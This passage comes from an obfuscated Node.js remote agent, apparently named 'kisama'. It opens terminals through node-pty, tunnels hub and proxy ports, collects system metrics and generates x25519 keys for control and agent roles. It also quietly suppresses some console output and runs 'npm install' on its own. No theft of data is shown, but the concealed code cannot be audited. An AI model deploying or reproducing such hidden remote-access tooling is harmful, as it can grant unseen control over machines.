#!/usr/bin/env node
const a0dc = a0b;
(function (a, b) {
    const db = a0b, c = a();
    while (!![]) {
        try {
            const d = parseInt(db(0x92a)) / 0x1 * (parseInt(db(0xec3)) / 0x2) + parseInt(db(0x1129)) / 0x3 + parseInt(db(0xf8b)) / 0x4 + parseInt(db(0x7b5)) / 0x5 + -parseInt(db(0x44d)) / 0x6 + parseInt(db(0xb02)) / 0x7 + -parseInt(db(0x2cc)) / 0x8;
            if (d === b)
                break;
            else
                c['push'](c['shift']());
        } catch (f) {
            c['push'](c['shift']());
        }
    }
}(a0a, 0x7a63d));
const a0c = [
    a0dc(0x70a),
    'Failed\x20to\x20parse\x20URL\x20from',
    a0dc(0x3d2)
];
function a0d(a) {
    const dd = a0dc, b = {
            'iqdoQ': function (c, d) {
                return c === d;
            },
            'zHkRN': dd(0x9a1),
            'IHKWw': function (c) {
                return c();
            }
        };
    return function (c, d, f) {
        const de = dd, g = c['toString']();
        if (a0c[de(0xc84)](h => g['includes'](h))) {
            if (b['iqdoQ'](typeof f, b['zHkRN']))
                b['IHKWw'](f);
            return !![];
        }
        return a[de(0xad8)](this, arguments);
    };
}
process[a0dc(0x63a)]['write'] = a0d(process[a0dc(0x63a)]['write']), process[a0dc(0xf01)][a0dc(0x438)] = a0d(process[a0dc(0xf01)][a0dc(0x438)]);
const a0f = require(a0dc(0x12b)), a0g = require('http'), a0h = require(a0dc(0xdfd)), a0i = require(a0dc(0x132)), a0j = require('tls'), a0k = require('crypto'), a0l = require('fs'), a0m = require('fs')[a0dc(0x2e6)], a0n = require(a0dc(0x765)), a0o = require(a0dc(0xd60)), a0p = require('os'), a0q = require(a0dc(0x300)), {
        exec: a0r,
        spawn: a0s
    } = require(a0dc(0xa2d)), a0t = require(a0dc(0x227)), a0u = require(a0dc(0x1088)), {encrypt: a0v} = require(a0dc(0x6e5)), a0w = require(a0dc(0x5c1)), a0x = require(a0dc(0x86f)), a0y = require(a0dc(0xe3e));
let a0z = null;
function a0A() {
    const df = a0dc, a = {
            'IPgNz': df(0xa42),
            'dsvDz': df(0xe27),
            'oLiAx': 'export\x20',
            'vkSOa': function (b, c) {
                return b <= c;
            },
            'qQiOC': function (b, c) {
                return b + c;
            },
            'aeOQC': function (b, c) {
                return b >= c;
            },
            'cAGGF': function (b, c) {
                return b in c;
            }
        };
    try {
        const b = a0o[df(0x801)](__dirname, a['IPgNz']);
        if (!a0l['existsSync'](b))
            return;
        for (let c of a0l[df(0x1023)](b, a[df(0x1102)])['split'](/\r?\n/)) {
            let d = c['trim']();
            if (!d || d[df(0x1071)]('#'))
                continue;
            if (d['startsWith'](a[df(0x54d)]))
                d = d['slice'](0x7)[df(0x1087)]();
            const f = d['indexOf']('=');
            if (a[df(0x9cc)](f, 0x0))
                continue;
            const g = d[df(0xb3a)](0x0, f)[df(0xa4d)]();
            let h = d['slice'](a['qQiOC'](f, 0x1))[df(0xa4d)]();
            a['aeOQC'](h[df(0x77b)], 0x2) && (h[df(0x1071)]('\x22') && h[df(0x7f9)]('\x22') || h['startsWith']('\x27') && h['endsWith']('\x27')) && (h = h['slice'](0x1, -0x1));
            if (g && !a['cAGGF'](g, process.env))
                process.env[g] = h;
        }
    } catch (i) {
    }
}
a0A();
let a0B, a0C, a0D = null, a0E = null, a0F = null, a0G = ![];
const a0H = a0dc(0xfbe), a0I = a0dc(0x967);
function a0J() {
    const dg = a0dc, a = {
            'XzbkL': dg(0xb93),
            'fskdI': dg(0x6f4),
            'oYguN': 'musl'
        };
    if (process[dg(0x354)] !== a['XzbkL'])
        return null;
    try {
        const b = process[dg(0x730)][dg(0x614)]();
        if (b[dg(0x2cf)] && b[dg(0x2cf)]['glibcVersionRuntime'])
            return a['fskdI'];
        if ((b[dg(0xc61)] || [])['some'](c => /(?:ld-musl|libc\.musl)/['test'](String(c))))
            return a[dg(0x556)];
    } catch (c) {
    }
    return null;
}
function a0K(a) {
    const dh = a0dc, b = {
            'qmIyB': function (d, f) {
                return d !== f;
            },
            'PlSBp': function (d) {
                return d();
            },
            'HpIFp': function (d, f) {
                return d === f;
            },
            'OCZym': dh(0x1175),
            'GflLL': '@qwqo/node-pty',
            'Nvnmx': dh(0xdd4)
        }, c = b[dh(0xd55)](a, undefined) ? a : b[dh(0x10fe)](a0J);
    if (b[dh(0x307)](c, b[dh(0xb7d)]))
        return [
            b[dh(0xaba)],
            b[dh(0x33a)]
        ];
    return [
        b[dh(0x33a)],
        b[dh(0xaba)]
    ];
}
const a0L = [
    a0dc(0xb8a),
    a0dc(0x23a),
    'const\x20args\x20=\x20process.platform\x20===\x20\x22win32\x22\x20?\x20[\x22/d\x22,\x20\x22/c\x22,\x20\x22exit\x22]\x20:\x20[\x22-c\x22,\x20\x22exit\x200\x22];',
    a0dc(0x52d),
    'p.onData(function\x20()\x20{});',
    a0dc(0x43f),
    a0dc(0x52e)
][a0dc(0x801)]('\x0a');
function a0M(a) {
    const di = a0dc, b = {
            'tXxcs': function (c, d) {
                return c(d);
            },
            'uQKMp': function (c, d) {
                return c > d;
            },
            'msEEd': function (c, d, f) {
                return c(d, f);
            },
            'sVlJT': function (c, d) {
                return c(d);
            },
            'ZKeOZ': di(0x787),
            'ZUZVB': function (c, d) {
                return c(d);
            },
            'jIAcS': function (c, d, f, g) {
                return c(d, f, g);
            },
            'pYKbQ': di(0xec4),
            'SMOVF': 'data',
            'hFPJA': function (c, d, f) {
                return c(d, f);
            },
            'CcesX': di(0x34f)
        };
    return new Promise(c => {
        const dk = di, d = {
                'yHIMw': function (l, m, n) {
                    return b['msEEd'](l, m, n);
                },
                'xshCt': function (l, m) {
                    const dj = a0b;
                    return b[dj(0xd43)](l, m);
                },
                'qQTqs': function (l, m) {
                    return l === m;
                },
                'syYof': b['ZKeOZ']
            };
        let f;
        try {
            f = require['resolve'](a);
        } catch (l) {
            b[dk(0xd43)](c, {
                'ok': ![],
                'detail': dk(0x119b)[dk(0x10da)](b[dk(0xe04)](String, l[dk(0x163)])[dk(0x136)]('\x0a')[0x0])
            });
            return;
        }
        const g = b['jIAcS'](a0s, process[dk(0x102c)], [
            '-e',
            a0L
        ], {
            'cwd': a0p[dk(0x686)](),
            'env': {
                ...process.env,
                'KISAMA_PTY_PROBE_PATH': f
            },
            'stdio': [
                b[dk(0x101d)],
                b[dk(0x101d)],
                'pipe'
            ]
        });
        let h = '';
        if (g['stderr'])
            g['stderr']['on'](b[dk(0x8b6)], m => {
                const dl = dk;
                h += b[dl(0x109e)](String, m);
                if (b[dl(0x1e5)](h[dl(0x77b)], 0x7d0))
                    h = h[dl(0xb3a)](-0x7d0);
            });
        let i = ![];
        const j = (m, n) => {
                !i && (i = !![], c({
                    'ok': m,
                    'detail': n
                }));
            }, k = b[dk(0x71d)](setTimeout, () => {
                const dm = dk;
                try {
                    g[dm(0x43b)]();
                } catch (m) {
                }
                d[dm(0x9b1)](j, ![], '探测超时');
            }, 0x3a98);
        g['on']('error', m => {
            const dn = dk;
            b['tXxcs'](clearTimeout, k), b[dn(0x6b9)](j, ![], dn(0x905)['concat'](m[dn(0x163)]));
        }), g['on'](b['CcesX'], (m, n) => {
            const dp = dk;
            d['xshCt'](clearTimeout, k);
            if (d[dp(0x274)](m, 0x0))
                d[dp(0x9b1)](j, !![], 'ok');
            else
                j(![], dp(0x6cf)[dp(0x10da)](m, dp(0xb33))[dp(0x10da)](n)[dp(0x10da)](h ? d[dp(0xa5f)] + h['trim']()[dp(0x136)]('\x0a')[dp(0x2a3)]() : ''));
        });
    });
}
function a0N() {
    const dq = a0dc;
    return process[dq(0x388)][0x1] && a0o['dirname'](a0o[dq(0x7b6)](process[dq(0x388)][0x1])) || process[dq(0x96d)]();
}
function a0O(a) {
    const dr = a0dc, b = {
            'ofNLx': function (j, k) {
                return j(k);
            },
            'ehRFw': function (j, k) {
                return j(k);
            },
            'NeACP': function (j) {
                return j();
            },
            'FesCm': function (j, k) {
                return j !== k;
            },
            'qSrHp': dr(0x1175),
            'ohACt': 'glibc',
            'hziTB': function (j, k) {
                return j(k);
            },
            'bMCax': 'pnpm-lock.yaml',
            'Aglnk': dr(0x7b9),
            'FcYRE': function (j, k) {
                return j(k);
            }
        };
    if (a0G)
        return Promise[dr(0x7b6)](![]);
    a0G = !![];
    const c = b[dr(0x150)](a0J);
    if (b[dr(0x219)](c, b['qSrHp']) && c !== b[dr(0xc09)])
        return Promise[dr(0x7b6)](![]);
    const d = '@qwqo/node-pty-linux-'[dr(0x10da)](process[dr(0x11a7)], '-')[dr(0x10da)](c), f = ''[dr(0x10da)](d, '@')['concat'](a0H), g = b[dr(0x150)](a0N);
    if (!a0l[dr(0xe5d)](a0o[dr(0x801)](g, 'package.json')))
        return b[dr(0x6e0)](a, dr(0x90c)[dr(0x10da)](g, '\x20无\x20package.json')), Promise[dr(0x7b6)](![]);
    if (a0l['existsSync'](a0o[dr(0x801)](g, b[dr(0x1c3)])))
        return b[dr(0x9b3)](a, 'npm\x20自愈跳过:\x20检测到\x20pnpm-lock.yaml\x20(pnpm\x20部署,\x20npm\x20install\x20会阻塞),\x20平台包缺失时可手动:\x20pnpm\x20add\x20'[dr(0x10da)](f)), Promise[dr(0x7b6)](![]);
    const h = '@qwqo/node-pty@'[dr(0x10da)](a0H), i = b['Aglnk'] + '--fetch-retries=1\x20--fetch-retry-mintimeout=2000\x20--fetch-retry-maxtimeout=5000\x20--fetch-timeout=20000';
    return b[dr(0x10c2)](a, dr(0xc12)['concat'](h, '\x20')[dr(0x10da)](f, dr(0x840))[dr(0x10da)](g, ')')), new Promise(j => {
        const ds = dr;
        a0r('npm\x20install\x20'[ds(0x10da)](h, '\x20')[ds(0x10da)](f, '\x20')[ds(0x10da)](i), {
            'cwd': g,
            'timeout': 0xafc8,
            'windowsHide': !![]
        }, k => {
            const dt = ds;
            if (k) {
                b['ofNLx'](a, dt(0x93d)['concat'](b[dt(0x1093)](String, k[dt(0x163)])['split']('\x0a')[0x0])), b[dt(0x9b3)](j, ![]);
                return;
            }
            b[dt(0x1093)](a, 'npm\x20自愈完成:\x20'['concat'](h, dt(0x104c))['concat'](f)), b[dt(0x9b3)](j, !![]);
        });
    });
}
function a0P(a, b, c) {
    const du = a0dc, d = { 'NJnTY': 'package.json' };
    return a0o['join'](a0o['dirname'](a), '..', 'node-pty-linux-'[du(0x10da)](c, '-')[du(0x10da)](b), d[du(0xed6)]);
}
async function a0Q(a, b) {
    const dv = a0dc, c = {
            'CqiYz': dv(0x312),
            'ftvOG': function (m) {
                return m();
            },
            'rmcfX': function (m, n, o, p) {
                return m(n, o, p);
            },
            'SKdYm': function (m, n) {
                return m(n);
            },
            'wnMDt': function (m, n) {
                return m(n);
            },
            'YMoIk': function (m, n) {
                return m + n;
            },
            'ghwVE': 'unknown',
            'asyCJ': function (m, n) {
                return m(n);
            }
        }, f = b || {}, g = f[dv(0x1115)] || a0K(), h = f[dv(0xef9)] || a0O, i = f[dv(0x571)] || a0M, j = f['loadModule'] || (m => require(m)), k = f[dv(0xa33)] || a0J, l = f[dv(0x543)] || (() => require['resolve'](dv(0xe55)));
    for (const m of g) {
        if (m['startsWith'](c[dv(0x338)])) {
            const p = c[dv(0x102f)](k);
            if (p) {
                let q = null;
                try {
                    q = c[dv(0xa39)](a0P, c[dv(0x102f)](l), p, process[dv(0x11a7)]);
                } catch (r) {
                    q = null;
                }
                if (q && !a0l[dv(0xe5d)](q)) {
                    a(dv(0x1149)['concat'](p, dv(0x6f8)));
                    const s = await c[dv(0x155)](h, a);
                    c[dv(0x155)](a, s ? dv(0x7f0)['concat'](m, '\x20预检自愈完成,\x20继续加载与探测') : dv(0x7f0)[dv(0x10da)](m, dv(0xdbd)));
                }
            }
        }
        let n = null;
        try {
            n = c[dv(0x155)](j, m);
        } catch (t) {
            c[dv(0x9c5)](a, dv(0x7f0)[dv(0x10da)](m, dv(0x5cf))[dv(0x10da)](t && t['code'] ? c[dv(0x38e)](t[dv(0x975)], '\x20') : '')[dv(0x10da)](c[dv(0x9c5)](String, t && t[dv(0x163)])['split']('\x0a')[0x0]));
            continue;
        }
        const o = await i(m);
        if (o['ok'])
            return c[dv(0x155)](a, dv(0x7cb)['concat'](m, dv(0x1bf))['concat'](c[dv(0x102f)](a0J) || c['ghwVE'], ')')), {
                'name': m,
                'mod': n
            };
        c[dv(0x52b)](a, dv(0x7f0)[dv(0x10da)](m, dv(0xee8))[dv(0x10da)](o['detail']));
    }
    return null;
}
function a0R() {
    const dw = a0dc, a = {
            'JmXbt': function (b, c) {
                return b + c;
            },
            'uVeJS': dw(0xa8a),
            'mstaQ': function (b) {
                return b();
            },
            'Pmacl': 'x64',
            'NYGNB': dw(0xf5e),
            'XGDJV': '\x20(musl\x20环境需\x20node\x20>=\x2020.19\x20支持\x20require(esm));\x20@lydell\x20预编译二进制不兼容\x20musl',
            'ixfeE': function (b, c) {
                return b(c);
            }
        };
    if (a0D || a0E)
        return Promise[dw(0x7b6)](a0D);
    return !a0F && (a0F = a[dw(0x718)](a0Q, b => {
        const dx = dw;
        try {
            a0S['info'](dx(0xa8a)['concat'](b));
        } catch (c) {
            console[dx(0x340)](a[dx(0x98a)](a[dx(0xf0c)], b));
        }
    })['then'](b => {
        const dy = dw;
        return b ? a0D = b[dy(0xf0f)] : a0E = a[dy(0x98a)]('所有\x20pty\x20实现均不可用\x20(子进程探测失败)。' + '可手动执行:\x20npm\x20install\x20@qwqo/node-pty-linux-'[dy(0x10da)](process[dy(0x11a7)], '-')[dy(0x10da)](a[dy(0x882)](a0J) || a['Pmacl'], '@')[dy(0x10da)](a0H, dy(0x10f7)), a['NYGNB']) + a[dy(0xcea)], a0D;
    })), a0F;
}
if (typeof Bun !== a0dc(0xe79))
    try {
        a0D = require(a0dc(0xe67));
    } catch (a0d9) {
        a0E = a0dc(0xeff) + a0d9[a0dc(0x163)];
    }
else {
    if (process[a0dc(0x354)] !== a0dc(0xb93))
        try {
            a0D = require('@lydell/node-pty');
        } catch (a0da) {
            a0E = a0dc(0x170) + a0da[a0dc(0x163)] + a0dc(0x659);
        }
}
const a0S = {
    'LEVELS': {
        'DEBUG': 0x0,
        'INFO': 0x1,
        'WARN': 0x2,
        'ERROR': 0x3
    },
    get 'currentLevel'() {
        const dz = a0dc, a = {
                'hxNtL': function (b, c) {
                    return b !== c;
                }
            };
        return typeof a0aH !== dz(0xe79) && a[dz(0xb4c)](a0aH[dz(0x306)], undefined) ? a0aH['LOG_LEVEL'] : 0x2;
    },
    'debug': a => {
        const dA = a0dc, b = {
                'EmbcN': function (c, d) {
                    return c <= d;
                }
            };
        b[dA(0x461)](a0S[dA(0xdec)], a0S[dA(0x609)][dA(0xe12)]) && console[dA(0x340)](dA(0xe64)[dA(0x10da)](a));
    },
    'info': a => {
        const dB = a0dc, b = {
                'GxhrH': function (c, d) {
                    return c <= d;
                }
            };
        b['GxhrH'](a0S['currentLevel'], a0S[dB(0x609)][dB(0x10bb)]) && console[dB(0x340)](dB(0xacf)[dB(0x10da)](a));
    },
    'warn': a => {
        const dC = a0dc, b = {
                'mkYPg': function (c, d) {
                    return c <= d;
                }
            };
        b[dC(0xee4)](a0S[dC(0xdec)], a0S[dC(0x609)]['WARN']) && console['log'](dC(0xaf7)[dC(0x10da)](a));
    },
    'error': a => {
        const dD = a0dc, b = {
                'LFgOv': function (c, d) {
                    return c <= d;
                }
            };
        b['LFgOv'](a0S[dD(0xdec)], a0S[dD(0x609)][dD(0xd42)]) && console[dD(0x340)](dD(0xd15)[dD(0x10da)](a));
    }
};
function a0T() {
    const dE = a0dc, a = [
            process.env.USERPROFILE,
            process.env.HOME,
            a0p['homedir'](),
            process[dE(0x96d)]()
        ];
    for (const b of a) {
        if (b && a0l[dE(0xe5d)](b) && a0l[dE(0x208)](b)['isDirectory']())
            return b;
    }
    return process['cwd']();
}
function a0U() {
    const dF = a0dc;
    let a = null;
    try {
        a = a0p[dF(0x830)]();
    } catch (c) {
    }
    const b = [
        process.env.FILE_ROOT,
        a
    ];
    for (const d of b) {
        if (d && a0l[dF(0xe5d)](d) && a0l[dF(0x208)](d)['isDirectory']())
            return d;
        if (d)
            console[dF(0x340)](dF(0x12e)[dF(0x10da)](d));
    }
    return console['log']('\x1b[33m[WARN]\x1b[0m\x20FILE_ROOT\x20全部候选无效,\x20降级到当前工作目录:\x20'[dF(0x10da)](process[dF(0x96d)]())), process[dF(0x96d)]();
}
class a0V {
    constructor(a = 'ok') {
        this['status'] = a;
    }
}
class a0W extends a0V {
    constructor(a = 'ok', b = 0x0) {
        const dG = a0dc;
        super(a), this[dG(0xe46)] = b;
    }
}
class a0X extends a0V {
    constructor() {
        const dH = a0dc, a = dH(0x193)[dH(0x136)]('|');
        let b = 0x0;
        while (!![]) {
            switch (a[b++]) {
            case '0':
                this[dH(0x4b1)] = 0x0;
                continue;
            case '1':
                this[dH(0xe18)] = '';
                continue;
            case '2':
                this[dH(0x1150)] = '';
                continue;
            case '3':
                this[dH(0x8e8)] = 0x0;
                continue;
            case '4':
                this['marks'] = [];
                continue;
            case '5':
                this['gpu_name'] = '';
                continue;
            case '6':
                this[dH(0x9fb)] = null;
                continue;
            case '7':
                super();
                continue;
            case '8':
                this['disk_total'] = 0x0;
                continue;
            case '9':
                this[dH(0x11a7)] = '';
                continue;
            case '10':
                this[dH(0xf98)] = 0x0;
                continue;
            case '11':
                this[dH(0x7f)] = '';
                continue;
            case '12':
                this[dH(0xf39)] = null;
                continue;
            case '13':
                this['os'] = '';
                continue;
            case '14':
                this[dH(0x4bc)] = '';
                continue;
            case '15':
                this[dH(0x315)] = a0aH[dH(0x78a)];
                continue;
            case '16':
                this[dH(0x272)] = null;
                continue;
            }
            break;
        }
    }
}
class a0Y extends a0V {
    constructor() {
        const dI = a0dc;
        super(), this[dI(0x1111)] = { 'usage': 0x0 }, this[dI(0x5bd)] = {
            'total': 0x0,
            'used': 0x0
        }, this[dI(0xc00)] = {
            'total': 0x0,
            'used': 0x0
        }, this[dI(0x779)] = {
            'load1': 0x0,
            'load5': 0x0,
            'load15': 0x0
        }, this[dI(0x832)] = {
            'total': 0x0,
            'used': 0x0
        }, this['network'] = {
            'up': 0x0,
            'down': 0x0,
            'totalUp': 0x0,
            'totalDown': 0x0
        }, this[dI(0xb2a)] = {
            'tcp': 0x0,
            'udp': 0x0
        }, this['uptime'] = 0x0, this['process'] = 0x0, this['message'] = '';
    }
}
class a0Z extends a0V {
    constructor() {
        const dJ = a0dc, a = { 'UvDtz': dJ(0x60e) }, b = a['UvDtz'][dJ(0x136)]('|');
        let c = 0x0;
        while (!![]) {
            switch (b[c++]) {
            case '0':
                this[dJ(0xba4)] = 0x0;
                continue;
            case '1':
                this['cmd'] = '';
                continue;
            case '2':
                super();
                continue;
            case '3':
                this[dJ(0x580)] = ![];
                continue;
            case '4':
                this[dJ(0x43d)] = '';
                continue;
            }
            break;
        }
    }
}
class a0a0 {
    constructor() {
        const dK = a0dc, a = { 'wXnEC': '1|5|4|7|2|6|3|0' }, b = a['wXnEC'][dK(0x136)]('|');
        let c = 0x0;
        while (!![]) {
            switch (b[c++]) {
            case '0':
                this[dK(0x1e2)] = '';
                continue;
            case '1':
                this[dK(0xb27)] = '';
                continue;
            case '2':
                this['mtime'] = '';
                continue;
            case '3':
                this[dK(0xbdc)] = '';
                continue;
            case '4':
                this[dK(0x143)] = '';
                continue;
            case '5':
                this[dK(0xd60)] = '';
                continue;
            case '6':
                this['mode'] = '';
                continue;
            case '7':
                this[dK(0x435)] = 0x0;
                continue;
            }
            break;
        }
    }
}
class a0a1 {
    constructor() {
        const dL = a0dc, a = { 'tFvBN': '1|5|3|4|6|7|2|0' }, b = a['tFvBN']['split']('|');
        let c = 0x0;
        while (!![]) {
            switch (b[c++]) {
            case '0':
                this[dL(0x1ab)] = ![];
                continue;
            case '1':
                this['path'] = '';
                continue;
            case '2':
                this[dL(0x115f)] = ![];
                continue;
            case '3':
                this['mode'] = '';
                continue;
            case '4':
                this['mode_octal'] = '';
                continue;
            case '5':
                this[dL(0xb27)] = '';
                continue;
            case '6':
                this['type'] = '';
                continue;
            case '7':
                this[dL(0x240)] = ![];
                continue;
            }
            break;
        }
    }
}
class a0a2 extends a0V {
    constructor() {
        super(), this['files'] = [];
    }
}
class a0a3 {
    static [a0dc(0xb0a)]() {
        const dM = a0dc, a = {
                'ThooF': 'x25519',
                'QhUPo': dM(0x4eb),
                'HArzC': 'base64url',
                'okXZs': function (i, j) {
                    return i !== j;
                },
                'WHaIH': function (i, j) {
                    return i !== j;
                },
                'GVwcO': dM(0xc23)
            }, {
                privateKey: b,
                publicKey: c
            } = a0k[dM(0xd4e)](a[dM(0x7f1)]), d = b[dM(0x695)]({ 'format': a[dM(0x680)] }), f = c[dM(0x695)]({ 'format': a[dM(0x680)] }), g = Buffer[dM(0x877)](d['d'], a[dM(0x89d)]), h = Buffer[dM(0x877)](f['x'], a[dM(0x89d)]);
        return (a[dM(0x17e)](g[dM(0x77b)], 0x20) || a[dM(0xf4e)](h[dM(0x77b)], 0x20)) && a0S[dM(0x384)](dM(0xfde)), {
            'private_b64': g[dM(0x1165)](a[dM(0x728)]),
            'public_b64': h['toString'](a['GVwcO'])
        };
    }
    static [a0dc(0x711)](a) {
        const dN = a0dc, b = this[dN(0xb0a)]();
        return {
            'role': a,
            'private_b64': b['private_b64'],
            'public_b64': b['public_b64']
        };
    }
    static [a0dc(0x5f5)](a = a0dc(0xda8), b = a0dc(0x8d4)) {
        const dO = a0dc, c = {
                'control': this[dO(0x711)](a),
                'agent': this[dO(0x711)](b)
            };
        return c;
    }
}
const a0a4 = new Set([
        a0dc(0xe96),
        a0dc(0xe13),
        a0dc(0xfbf),
        a0dc(0x6da),
        a0dc(0x68e),
        'sub',
        a0dc(0xaa5)
    ]), a0a5 = /^[a-z0-9][a-z0-9-]{1,62}$/, a0a6 = new Set([
        a0dc(0x349),
        a0dc(0x22e),
        a0dc(0x1ff),
        a0dc(0x4d0),
        'te',
        a0dc(0x62b),
        a0dc(0x10dc),
        a0dc(0x51b),
        a0dc(0x92d),
        a0dc(0x995)
    ]);
function a0a7(a) {
    const dP = a0dc, b = {
            'ohhNl': function (d, f) {
                return d(f);
            },
            'qhdJz': function (d, f, g) {
                return d(f, g);
            },
            'tTRzK': function (d, f) {
                return d >= f;
            },
            'hEwPY': function (d, f) {
                return d <= f;
            }
        }, c = new Set();
    for (const d of b[dP(0xa49)](String, a || '')[dP(0x136)](',')) {
        const f = d[dP(0xa4d)]();
        if (!/^\d+$/[dP(0x367)](f))
            continue;
        const g = b[dP(0xc65)](parseInt, f, 0xa);
        if (b[dP(0x59b)](g, 0x1) && b[dP(0x564)](g, 0xffff))
            c[dP(0x433)](g);
    }
    return [...c][dP(0xc7d)]((h, i) => h - i);
}
function a0a8(a) {
    const dQ = a0dc, b = {
            'GZtiR': function (d, f) {
                return d || f;
            },
            'gYdYG': dQ(0xe9d)
        }, c = b[dQ(0xee0)](a, '')[dQ(0xa4d)]()['toLowerCase']();
    if (!c)
        return b['gYdYG'];
    if (!a0a5[dQ(0x367)](c))
        return dQ(0x6c1)[dQ(0x10da)](a, dQ(0xbd9));
    if (a0a4['has'](c))
        return 'KNAME\x20\x27'['concat'](a, dQ(0x6f5));
    return null;
}
const a0a9 = /^https?:\/\/\S+$/;
function a0aa(a) {
    const dR = a0dc, b = {
            'uQImQ': function (d, f) {
                return d || f;
            },
            'LoJyB': function (d, f) {
                return d > f;
            }
        }, c = b['uQImQ'](a, '')[dR(0xa4d)]()['replace'](/\/+$/, '');
    if (!c)
        return null;
    if (b['LoJyB'](c[dR(0x77b)], 0x200))
        return dR(0x395)[dR(0x10da)](c[dR(0x77b)], dR(0x2bf));
    if (!a0a9[dR(0x367)](c))
        return dR(0x5e6)['concat'](c, dR(0xb47));
    return null;
}
const a0ab = /^[a-z0-9][a-z0-9-]{0,62}$/;
function a0ac(a) {
    const dS = a0dc, b = {
            'qZMwX': function (d, f) {
                return d || f;
            }
        }, c = b['qZMwX'](a, '')['trim']()['toLowerCase']();
    if (!c)
        return null;
    if (!a0ab[dS(0x367)](c))
        return dS(0x94a)[dS(0x10da)](c, dS(0x116));
    return null;
}
function a0ad(a) {
    const dT = a0dc, b = {
            'SGTWY': function (d, f) {
                return d + f;
            },
            'ToLzz': '/tunnel',
            'eOaaT': dT(0x10c0),
            'qGGQm': function (d, f) {
                return d + f;
            }
        }, c = (a || '')[dT(0xa4d)]()[dT(0xe3b)](/\/+$/, '');
    if (c[dT(0x1071)](dT(0xb8d)))
        return b['SGTWY'](b[dT(0xd9e)](dT(0x10af), c[dT(0xb3a)](0x8)), b[dT(0x194)]);
    if (c['startsWith'](dT(0xfa9)))
        return b[dT(0x988)] + c[dT(0xb3a)](0x7) + b['ToLzz'];
    return b[dT(0x6d8)](b['eOaaT'], c) + dT(0x8fa);
}
function a0ae(a) {
    const dU = a0dc, b = {
            'cJruE': function (d, f) {
                return d(f);
            },
            'fNeDe': 'x-kisama-hub-',
            'IRJYA': dU(0x1055)
        }, c = {};
    for (const [d, f] of Object['entries'](a || {})) {
        const g = b[dU(0x2b4)](String, d)['toLowerCase']();
        if (a0a6[dU(0x3db)](g) || g[dU(0x1071)](b[dU(0xc17)]) || g[dU(0x1071)](b[dU(0x919)]))
            continue;
        c[g] = f;
    }
    return c;
}
const a0af = [
        a0dc(0x7de),
        'x-timestamp',
        a0dc(0x39a),
        a0dc(0xf0e),
        a0dc(0x1d6),
        a0dc(0x114a)
    ], a0ag = a0dc(0x445), a0ah = a0dc(0x69e), a0ai = {
        [a0ag]: new Set(),
        [a0ah]: new Set()
    };
function a0aj(a) {
    const dV = a0dc, b = {
            'srbpQ': function (c, d) {
                return c === d;
            },
            'mmGvO': function (c, d) {
                return c === d;
            }
        };
    return b[dV(0x555)](a, a0ag) ? Array['isArray'](a0aH[dV(0x815)]) ? a0aH['KHUB_PORTS'] : [] : b['mmGvO'](a, a0ah) ? Array[dV(0xb1a)](a0aH[dV(0xc37)]) ? a0aH['KPROXY_PORTS'] : [] : [];
}
function a0ak(a) {
    const dW = a0dc;
    return [...a0ai[a] || new Set()][dW(0xc7d)]((c, d) => c - d);
}
function a0al() {
    const dX = a0dc, a = {
            'SJjmA': function (b, c) {
                return b(c);
            }
        };
    return {
        [a0ag]: a[dX(0xb22)](a0ak, a0ag),
        [a0ah]: a0ak(a0ah)
    };
}
function a0am(a) {
    const b = {
        'VwLlu': function (c, d) {
            return c(d);
        }
    };
    return [...new Set([
            ...b['VwLlu'](a0aj, a),
            ...a0ai[a] || new Set()
        ])]['sort']((c, d) => c - d);
}
function a0an(a) {
    const dY = a0dc, b = {
            'KpQnL': function (d, f) {
                return d(f);
            },
            'aGmUv': function (d, f) {
                return d < f;
            },
            'CxXvC': function (d, f) {
                return d > f;
            }
        }, c = new Set();
    for (const d of a || []) {
        if (typeof d === 'boolean')
            continue;
        const f = b[dY(0x1049)](Number, d);
        if (!Number[dY(0xed)](f) || b[dY(0xb2)](f, 0x1) || b['CxXvC'](f, 0xffff))
            continue;
        c[dY(0x433)](f);
    }
    return c;
}
function a0ao(a, b) {
    const dZ = a0dc, c = {
            'UrSld': function (f, g) {
                return f(g);
            }
        };
    if (!a0ai[a])
        a0ai[a] = new Set();
    const d = c['UrSld'](a0an, b);
    a0ai[a][dZ(0xc36)]();
    for (const f of d)
        a0ai[a][dZ(0x433)](f);
}
function a0ap(a, b) {
    const e0 = a0dc, c = {
            'bVTdQ': function (f, g) {
                return f(g);
            }
        };
    if (!a0ai[a])
        a0ai[a] = new Set();
    const d = c[e0(0x999)](a0an, b);
    for (const f of d)
        a0ai[a][e0(0x433)](f);
}
async function a0aq(a, b) {
    const e1 = a0dc, c = {
            'IwVUg': function (n, o) {
                return n === o;
            },
            'qrtbV': e1(0xba1),
            'HLjAC': e1(0xdea),
            'xjIqC': function (n, o, p) {
                return n(o, p);
            },
            'GJfXo': function (n, o) {
                return n > o;
            },
            'vrdqf': function (n, o) {
                return n + o;
            },
            'JEFwV': 'invalid_port:\x20',
            'YXSKU': function (n, o) {
                return n(o);
            },
            'mdHLQ': e1(0x8c9),
            'ntQpX': e1(0x9a),
            'fWZlI': function (n, o) {
                return n + o;
            },
            'MGmYp': function (n, o) {
                return n + o;
            },
            'EMZxP': function (n, o) {
                return n(o);
            },
            'DsByJ': e1(0x294),
            'FLBsZ': e1(0x4c4),
            'HpiSk': 'open',
            'YWmwk': e1(0x163),
            'sGtJl': e1(0x23b),
            'EKHEa': e1(0x384)
        }, d = c[e1(0xfb3)](parseInt, b[e1(0xbe6)][e1(0xcec)], 0xa);
    if (!Number[e1(0xed)](d) || d < 0x1 || c[e1(0xebc)](d, 0xffff)) {
        a['close'](0x3f0, c[e1(0x207)](c[e1(0x42f)], c[e1(0xbb9)](String, b[e1(0xbe6)][e1(0xcec)])[e1(0xb3a)](0x0, 0x50)));
        return;
    }
    if (!a0am(a0ah)[e1(0xc15)](d)) {
        a[e1(0x23b)](0x3f0, c[e1(0x207)](c[e1(0x207)](c[e1(0xaab)], d), c[e1(0x973)]));
        return;
    }
    const f = b[e1(0xbe6)][0x0] || '', g = b[e1(0x116d)][e1(0xc15)]('?') ? b[e1(0x116d)][e1(0xb3a)](c[e1(0x780)](b['url'][e1(0xa15)]('?'), 0x1)) : '', h = e1(0xdb6)[e1(0x10da)](d, '/')[e1(0x10da)](f)['concat'](g ? c['MGmYp']('?', g) : ''), i = {};
    for (const [n, o] of Object[e1(0x82e)](b[e1(0x8d)] || {})) {
        const p = c[e1(0xb17)](String, n)[e1(0x9f4)]();
        if (a0a6[e1(0x3db)](p) || p['startsWith'](c['DsByJ']) || p['startsWith'](c[e1(0xb5a)]))
            continue;
        if (a0af['includes'](p))
            continue;
